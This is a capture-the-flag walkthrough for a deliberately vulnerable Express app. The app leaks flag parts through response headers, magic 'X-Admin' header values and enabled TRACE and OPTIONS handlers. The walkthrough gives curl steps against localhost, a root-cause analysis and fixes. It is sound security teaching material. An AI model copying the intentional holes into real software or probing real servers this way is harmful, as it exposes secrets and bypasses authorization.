# HTTP Headers — Walkthrough

| | |
|---|---|
| **Vulnerability** | Secret exposure in response headers and debug HTTP methods |
| **App** | [`vuln-apps/http-headers/app/`](../app/) |
| **Stack** | Node.js, Express, EJS, Docker |

## Running locally

```bash
cd vuln-apps/http-headers/app
docker build -t ivwa-http-headers .
docker run --rm -p 127.0.0.1:3002:3000 \
  -e FLAG_1='part1' \
  -e FLAG_2='part2' \
  -e FLAG_3='part3' \
  -e FLAG_4='part4' \
  ivwa-http-headers
```

Open <http://localhost:3002>. The four flag parts come from the `FLAG_1`, `FLAG_2`, `FLAG_3`, and `FLAG_4` environment variables; replace the placeholder parts above with your own values. `FLAG_1` through `FLAG_4` are concatenated in order to form the final flag. Passing the values with `-e` avoids the literal quote characters that Docker's `--env-file` keeps when reading the quoted values in `.env.example`.

## The vulnerability

The server exposes four pieces of the flag in response headers, gated by custom headers and unusual HTTP methods:

```js
app.get("/", (req, res) => {
  if (req.headers["x-admin"] === "goated_af") {
    res.set({ FTag: process.env.FLAG_1 });
  }
  res.render("home");
});

app.post("/", (req, res) => {
  if (req.headers["x-admin"] === "goated") {
    res.set({ FTag: process.env.FLAG_2 });
    res.render("home");
  } else {
    res.status(403).send("Forbidden");
  }
});

app.options("/", (req, res) => {
  res.set({ FTag: process.env.FLAG_3 });
  res.render("home");
});

app.trace("/", (req, res) => {
  res.set({
    "ALLOW-POST-HEADER": "X-ADMIN: goated",
    FTag: process.env.FLAG_4,
    "ALLOW-GET-HEADER": "X-ADMIN: goated_af",
  });
  res.render("home");
});
```

The dashboard body never displays a flag. The values are added as HTTP response headers under `FTag`, and the `TRACE` handler also advertises the header values needed for the `GET` and `POST` handlers.

## Exploit steps

All responses below are inspected with `-D -` so curl prints the response headers and `-o /dev/null` discards the HTML body.

### Part 1 — GET with the custom header

```bash
curl -s -D - -o /dev/null \
  -H 'X-Admin: goated_af' \
  http://localhost:3002/
```

Look for the `FTag` response header. This is `FLAG_1`.

### Part 2 — POST with a different custom header

```bash
curl -s -D - -o /dev/null \
  -X POST \
  -H 'X-Admin: goated' \
  http://localhost:3002/
```

The response contains `FTag: <FLAG_2>`. Without the matching header, the route returns `403 Forbidden`.

### Part 3 — OPTIONS

```bash
curl -s -D - -o /dev/null -X OPTIONS http://localhost:3002/
```

The `OPTIONS` handler returns `FTag: <FLAG_3>` without requiring any custom header.

### Part 4 — TRACE

```bash
curl -s -D - -o /dev/null -X TRACE http://localhost:3002/
```

The response includes `FTag: <FLAG_4>` along with:

```text
ALLOW-POST-HEADER: X-ADMIN: goated
ALLOW-GET-HEADER: X-ADMIN: goated_af
```

The `TRACE` handler reveals the magic headers expected by the other two methods. The HTML source's `<!-- HTTP Methods -->` comment near the Orders row is a small hint toward method testing.

### Combine the parts

Join the four `FTag` values in numeric order (`FLAG_1` + `FLAG_2` + `FLAG_3` + `FLAG_4`) to form the flag.

## Root cause

The app relies on security through obscurity and on server behaviour that should never ship:

- Secret material is placed in response headers, where it can leak through proxies, logs, browser extensions, and monitoring tools.
- Authorization is decided by fixed magic header values (`X-Admin: goated_af` and `X-Admin: goated`) rather than a verified session or identity.
- `TRACE` is explicitly enabled, and it discloses the headers required by the other handlers.
- `OPTIONS` has been overridden to return a secret part, turning a protocol-level capability query into a data leak.
- The values are split into parts, but each part is independently retrievable; splitting a secret does not protect it.

## How to fix it

Do not put secrets in headers, and do not use custom headers as authentication:

```js
app.get("/", requireSession, (req, res) => {
  res.render("home");
});

app.post("/", requireSession, requireRole("admin"), (req, res) => {
  // Handle the state change here.
});

app.all("*", (req, res) => {
  res.status(405).set("Allow", "GET, POST").end();
});
```

Additional hardening:

- Remove `app.trace(...)` and the custom `app.options(...)` secret handler entirely. Reject methods you do not support with `405 Method Not Allowed`.
- Never send flags, tokens, or internal diagnostics in custom response headers. Keep secrets server-side and only return data the caller is authorized to see.
- Replace magic header checks with real session authentication and server-side authorization.
- If `TRACE` must be blocked at the edge, disable it in the reverse proxy or load balancer as well; do not rely on the application alone.
- Disable `X-Powered-By` with `app.disable("x-powered-by")` and set appropriate security headers (`Content-Security-Policy`, `X-Content-Type-Options`, `Referrer-Policy`, and so on).
- Rotate any credential or flag that was ever exposed in a response header or log.

## Design notes

- The app reads `FLAG_1` through `FLAG_4` from the environment; it does not assemble the final flag. Joining the parts is part of the exercise.
- `FLAG` is present in `.env.example` but is not used by this app; the four part variables are what matter.
- Docker Compose maps the app to host port `3002`, but its Compose file does not forward the flag variables. Use the explicit `docker run` command above to supply all four parts.
- Documentation sits outside `app/`, so the Docker build context does not include this walkthrough.
